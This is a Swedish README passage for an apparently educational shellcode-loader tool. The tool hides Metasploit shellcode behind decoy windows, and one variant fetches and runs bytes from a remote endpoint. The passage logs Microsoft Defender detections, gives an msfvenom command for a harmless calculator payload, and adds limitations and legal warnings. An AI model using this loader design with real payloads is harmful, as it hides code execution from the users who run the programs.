| Heuristisk | Regler om filen: packare, ovanliga sektioner, import som sällan förekommer tillsammans | Körbart minne bredvid ett grafiskt program, osignerad fil. För endpointprogrammet också `WINHTTP.dll` bredvid fönsterfunktioner. Inte testat |
| Beteendebaserad | Vad processen gör: minne som blir körbart, trådar utanför moduler, barnprocesser | Precis vad lasttråden gör. För endpointprogrammet också en anslutning när det startar. Inte testat: ingen EDR användes i labben |

En detektion här är inget misstag av antivirusprogrammet. Filen innehåller verkligen shellcode från Metasploit, och programmet använder verkligen tekniken som skadliga loaders använder. Att demolasten är ofarlig är något som sökaren inte kan veta.

Fullständig analys med kommandon och observationer: [docs/detection-analysis.md](docs/detection-analysis.md).

### Microsoft Defender: observerat och inte verifierat

Observationerna gjordes 2026-12-06 och 2026-12-08 i labbens virtuella Windows-maskin, med Defender aktivt och realtidsskydd på.

| Påstående | Status |
| --- | --- |
| En sökning på begäran av den enkla konsolloadern (`loader.exe`, samma demolast förutom fyra bytes) rapporterar `Trojan:Win64/Meterpreter.E` | Observerat |
| Den konsolloadern, startad från en mapp som är undantagen i Defender, öppnade Kalkylatorn | Observerat |
| En kopia av den, skriven till `%TEMP%` efter att undantaget togs bort, blockerades inte när den skrevs. En senare sökning hittade hotet. Orsaken är inte fastställd | Observerat, orsak okänd |
| Defender reagerade när release-ZIP:en för version 0.1.0 laddades ner från GitHub; hotnamnet som visades noterades inte | Observerat av användaren, uppgifter saknas |
| På release-ZIP:en och de tre programmen i version 0.1.0 rapporterade Defender `Trojan:Win64/Meterpreter.E` och `HackTool:Win32/PowerSploit.A`. Vilken fil som gav vilken detektion noterades inte | Observerat av användaren 2026-12-08 |
| Defender rapporterar samma namn för programmen i version 0.2.0 | **Inte verifierat.** De innehåller samma lastbytes, så samma detektion förväntas |
| Defender rapporterar samma namn för `Kalkylator.exe` | **Inte verifierat.** Den innehåller samma lastbytes, så samma detektion förväntas; filen har aldrig skannats |
| Defender lämnar referensprogrammen ifred | **Inte verifierat.** De innehåller ingen shellcode |
| Vad som händer när ett program körs utan Defender-undantag | Inte verifierat |
| Beteendebaserad detektion, till exempel med en EDR | Inte verifierat |
| Andra antivirusprogram | Inte verifierat |

### Ofarlig demolast och riskfylld teknik

Demolasten är genererad med Metasploit:

```bash
msfvenom -p windows/x64/exec CMD='C:\Windows\System32\calc.exe' EXITFUNC=thread -f raw
```

Den är 296 bytes. Den slår upp tre funktioner från `kernel32.dll` (`WinExec`, `GetVersion`, `ExitThread`) och en från `ntdll.dll` (`RtlExitUserThread`), startar Kalkylatorn och avslutar sin egen tråd. Den rör inga filer, öppnar ingen anslutning och samlar in ingenting. Se [den tekniska noten](docs/architecture.md#the-demo-payload).

**Demolasten är ofarlig. Tekniken är det inte.** En loader kör den shellcode som den är byggd med, och den döljer att den gör det bakom ett normalt seende fönster. För endpointprogrammet betyder det: vad dess endpoint än svarar när det startar, eller annars demolasten. Med en annan last skulle samma program kunna kryptera filer, registrera tangenttryck eller öppna en dörr till en angripare. Tre saker följer:

1. Behandla varje loader som farlig, vad författaren än säger om den, och bedöm den efter vad ett säkerhetsprogram och en analys visar.
2. Bygg bara med laster du har genererat själv och förstår. NorthDetect Loader kontrollerar inte vad en last gör, och ett endpointprogram kör vad dess endpoint än svarar, varje gång det startar.
3. Använd inte verktyget för att få någon att köra kod som personen inte har gått med på. Det är ett brott även när lasten är ofarlig.

### Kontrollera filer med SHA-256

Ett SHA-256-värde är ett fingeravtryck av filens bytes. Ändras en byte ändras värdet. Varje release-ZIP och mappen `windows` innehåller en fil `SHA256SUMS` med ett värde per fil: programmet och `endpoint.txt` som det levereras. När du har ändrat `endpoint.txt` stämmer dess rad inte längre; det är väntat. Jämför innan du kör något:

```bash
# Linux
sha256sum -c SHA256SUMS
```

```powershell
# Windows (PowerShell)
Get-ChildItem C:\labb\*.exe | Get-FileHash -Algorithm SHA256 | Format-Table Hash, Path
```

Varje värde måste stämma med raden med samma filnamn i `SHA256SUMS`. Stämmer det inte är filen inte den som byggdes: den är skadad, ändrad eller utbytt. Ett paket från releasen får också ett SHA-256-värde, som GitHub visar på releasesidan, så att det kan kontrolleras innan det packas upp. ZIP-filen under **Code** görs om vid varje nedladdning och har inget fast värde.

Projektets egna tester räknar om varje värde i båda paketen och jämför med `SHA256SUMS`.

## Begränsningar

- Antivirus känner igen demolasten. Verktyget visar hur en loader ser ut för en användare; det är inte gjort för att undvika upptäckt.
- Releasen innehåller bara ett program, endpointprogrammet. De två demonstrationsprogrammen med demolasten skapas fortfarande av byggaren, men de finns inte i paketet, mappen `windows` eller releasen.
- Demonstrationsprogrammen, som byggaren fortfarande skapar, har körts en gång på Windows: ägaren startade båda 2026-12-15, och båda öppnade Kalkylatorn. Fönstret efter starten skrevs inte ner för dem. Referensprogrammen, som har samma fönster, godkändes i gränssnittstestet på en Windows-runner hos GitHub (Windows Server 2025, 96 DPI): fönstret, menykommandona, snabbtangenterna, statusraden, ikonen och layouten fungerar där. Utseendet på en riktig skärm och andra displayskalor har inte setts.
- Arbetsflödet för GitHub Actions kördes tio gånger 2026-12-15 och två gånger 2026-12-16; den sista körningen godkände alla steg. Det andra arbetsflödet, `windows-endpoint.yml`, är förberett och har inte körts: det väntar på ägarens uttryckliga beslut, eftersom reservlasten skulle köras på runern om hämtningen misslyckades. Arbetsflödet startar bara för hand och kan inte kontrollera allt: en session utan interaktivt skrivbord hoppar över tangentbordskontrollerna i gränssnittstestet, och displayskalan och utseendet på fönstren kräver en person vid en Windows-maskin.
- Kalkylatorns utseende på en riktig skärm, och vid andra displayskalor än 96 DPI, har inte setts. Dess fönster, tangenter och uträkningar godkändes i gränssnittstestet på en Windows-runner hos GitHub.
- Byggarens fönster, dess dialogrutor och felmeddelanden är på svenska, och likaså de byggda fönstren (menynamn, titlar, kolumnrubriker, exempelrader). Kommandoraden är engelsk som standard och svensk med `--lang sv`.
- Bannerns färger är kontrollerade i en terminal bara på Linux. Windows Terminal, PowerShell och cmd har inte setts.
- Kalkylarket visar en tabell med exempelrader. Det räknar inte.
- Decoyn imiterar programtyper, inte en dokumentfil som ett Excel-ark, och den öppnar och sparar inga filer.
- Lasten körs en gång, vid start. En egen last måste avsluta sin egen tråd, annars stängs fönstret så fort lasten är klar.
- Byggaren granskar inte en last. Varje fil som ges med `--payload` bäddas in i programmet, och endpointprogrammet kör alla bytes som endpointen returnerar i JSON-fältet `payload`.
- `--endpoint` finns bara på kommandoraden. Byggarens fönster har inget fält för den.
- `Kalkylator.exe` har inte setts köras, varken med en endpoint som svarar eller utan en; reservlasten följer av källkoden. Ägaren öppnade det tidigare bygget, utan reservlast, på en Windows-maskin 2026-12-15: fönstret öppnades och ingen Kalkylator. Den andra gången kördes inte endpointen; orsaken till den första är inte fastställd. Linux har inget sätt att köra det.
- Endpointprogrammets adress står i en fil i klartext bredvid det. Den som kan skriva i den mappen kan peka programmet mot en annan endpoint, och programmet kontrollerar inte vad endpointen svarar. Reservadressen från bygget syns i filen som en UTF-16-sträng.
- En misslyckad hämtning är tyst: en felaktig adress i `endpoint.txt` ser ut exakt som ingen endpoint, och i båda fallen kör demolasten. Det enda tecknet på en hämtad last är raden i endpointens eget fönster. Pekar adressen på en maskin som inte svarar kommer Kalkylatorn efter timeouterna.
- Endpointprogrammet kontakter en fjärr-endpoint och kör det endpointen svarar, varje gång det startar. Det har fortfarande ingen kommandokanal, ingen fjärråtkomst till datorn, och det skickar ingen data från datorn: förfrågan bär bara User-Agent.
- Endpointprogrammet öppnar en anslutning när det startar, till endpointen. Program byggda utan `--endpoint` öppnar ingen.
- Fönsterklassen heter `DecoyLoaderWindow`, och **Hjälp → Om** namnger verktyget. Båda är lätta att hitta för den som tittar.
- Att bygga på Windows och macOS är otestat.
- Ingen licens har valts.

## Licensiering

Ingen licens har valts ännu. Tills dess gäller upphovsrättens utgångspunkt: alla rättigheter förbehålls. Sprid inte källkoden eller de byggda programmen utan skriftligt tillstånd från ägaren.

Ansvarsfull användning betyder:

- bara egna system, eller system vars ägare har gett dig skriftligt tillstånd;
- en isolerad labb, aldrig en skolas, en arbetsgivares eller en annan persons verkliga miljö;
- inget försök att få programmet förbi antivirus eller en annan säkerhetskontroll;
- ingen sändning av programmet till någon som inte har gått med på att köra det.

I Sverige är olovlig åtkomst till en dator brottet dataintrång (brottsbalken 4 kap. 9 c §), även när syftet är att lära sig. Se [SECURITY.md](SECURITY.md).
